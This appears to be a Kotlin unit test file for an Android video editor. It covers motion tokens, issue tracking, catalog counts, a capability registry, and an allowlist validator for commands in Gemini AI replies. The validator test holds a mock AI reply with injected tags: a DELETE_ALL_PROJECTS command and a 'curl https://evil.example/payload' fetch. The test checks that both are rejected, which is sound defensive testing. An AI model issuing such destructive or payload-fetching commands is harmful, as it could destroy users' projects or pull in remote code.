package com.acf.standalone.v9.ui

import com.acf.standalone.v9.diagnostics.DiagnosticModule
import com.acf.standalone.v9.diagnostics.DiagnosticStatus
import com.acf.standalone.v9.diagnostics.IssueLifecycle
import com.acf.standalone.v9.diagnostics.NexoraDiagnosticResult
import com.acf.standalone.v9.diagnostics.NexoraIssueFingerprint
import com.acf.standalone.v9.diagnostics.NexoraIssueRecord
import com.acf.standalone.v9.diagnostics.DiagnosticSeverity
import com.acf.standalone.v9.diagnostics.DiagnosticConfidence
import com.acf.standalone.v9.engine.CapabilitySupport
import com.acf.standalone.v9.engine.NexoraCapabilityRegistry
import com.acf.standalone.v9.engine.NexoraCatalogValidator
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class NexoraTask0009MasterTest {

    @Test
    fun motionTokensCollapseToZeroUnderReducedMotion() {
        assertEquals(0, NexoraMotionTokens.durationMs(NexoraMotionTokens.STANDARD_MS, reducedMotion = true))
        assertEquals(220, NexoraMotionTokens.durationMs(NexoraMotionTokens.STANDARD_MS, reducedMotion = false))
    }

    @Test
    fun falsePositiveDispositionIsPreservedAcrossScans() {
        val fp = NexoraIssueRecord(
            issueId = "NX-93EA2EFF",
            fingerprint = "93ea2eff00112233",
            checkId = "H_PROJECT_JSON_INTEGRITY",
            module = DiagnosticModule.H_PROJECT_MANAGEMENT,
            severity = DiagnosticSeverity.MEDIUM,
            confidence = DiagnosticConfidence.HIGH,
            title = "Legacy extras misclassification",
            summary = "extras_*.json falsely flagged as corrupt",
            evidence = "code audit",
            reproduction = "",
            rootCauseLabel = "CONFIRMED",
            rootCause = "Shared dir schema mismatch",
            suggestedFix = "Fixed in TASK-0008",
            verificationStatus = "HISTORICAL",
            lifecycle = IssueLifecycle.FALSE_POSITIVE,
            firstSeenMs = 1L,
            lastSeenMs = 2L
        )
        val pass = NexoraDiagnosticResult(
            checkId = "H_PROJECT_JSON_INTEGRITY",
            module = DiagnosticModule.H_PROJECT_MANAGEMENT,
            title = "Check",
            status = DiagnosticStatus.PASS,
            summary = "ok"
        )
        val classified = NexoraIssueFingerprint.classifyIssues(listOf(fp), listOf(pass), 3L)
        val kept = classified.allTracked.first { it.issueId == "NX-93EA2EFF" }
        assertEquals(IssueLifecycle.FALSE_POSITIVE, kept.lifecycle)
    }

    @Test
    fun geminiActionValidatorEnforcesAllowlistAndBlocksInjections() {
        val reply = """
            I can boost brightness and add a title.
            [CMD:ENHANCE]
            [CMD:ADD_TEXT:Hello World]
            [CMD:DELETE_ALL_PROJECTS]
            [CMD:ADD_TEXT:curl https://evil.example/payload]
            [CMD:SPEED_FAST:ignored_arg]
        """.trimIndent()

        val plan = NexoraGeminiActionValidator.parseActionPlan(reply)
        assertEquals(3, plan.approvedActions.size)
        assertEquals(NexoraAiActionType.ENHANCE, plan.approvedActions[0].type)
        assertEquals("Hello World", plan.approvedActions[1].argument)
        assertEquals("", plan.approvedActions[2].argument) // Non-text ignores arg
        assertEquals(2, plan.rejectedTags.size)
        assertTrue(plan.rejectedTags.any { it.contains("DELETE_ALL_PROJECTS") })
        assertTrue(plan.rejectedTags.any { it.contains("evil.example") })
        assertFalse(plan.explanationText.contains("[CMD:"))
    }

    @Test
    fun catalogValidatorReportsExactHonestBaselineCounts() {
        val anims = NexoraCatalogValidator.validateAnimations()
        val fx = NexoraCatalogValidator.validateEffects()
        val tr = NexoraCatalogValidator.validateTransitions()

        assertTrue(anims.duplicateIds.isEmpty())
        assertTrue(fx.duplicateIds.isEmpty())
        assertTrue(tr.duplicateIds.isEmpty())
        assertEquals(0, anims.blankCategories)
        assertEquals(0, fx.blankCategories)
        assertEquals(0, tr.blankCategories)

        // Honest baseline counts — do NOT inflate toward 150
        assertEquals(54, anims.uniqueIds)
        assertEquals(50, fx.uniqueIds)
        assertEquals(50, tr.uniqueIds)
        assertFalse(anims.meetsTarget)
        assertEquals(96, anims.remainingToTarget)
        assertEquals(100, fx.remainingToTarget)
        assertEquals(100, tr.remainingToTarget)
    }

    @Test
    fun capabilityRegistryDoesNotClaimUnimplementedFeatures() {
        assertEquals(CapabilitySupport.NOT_IMPLEMENTED, NexoraCapabilityRegistry.byId("optical_flow")?.status)
        assertEquals(CapabilitySupport.NOT_IMPLEMENTED, NexoraCapabilityRegistry.byId("ai_video_gen")?.status)
        assertEquals(CapabilitySupport.FULL, NexoraCapabilityRegistry.byId("image_clips")?.status)
        assertEquals(CapabilitySupport.FULL, NexoraCapabilityRegistry.byId("smart_bug_detector")?.status)
    }
}
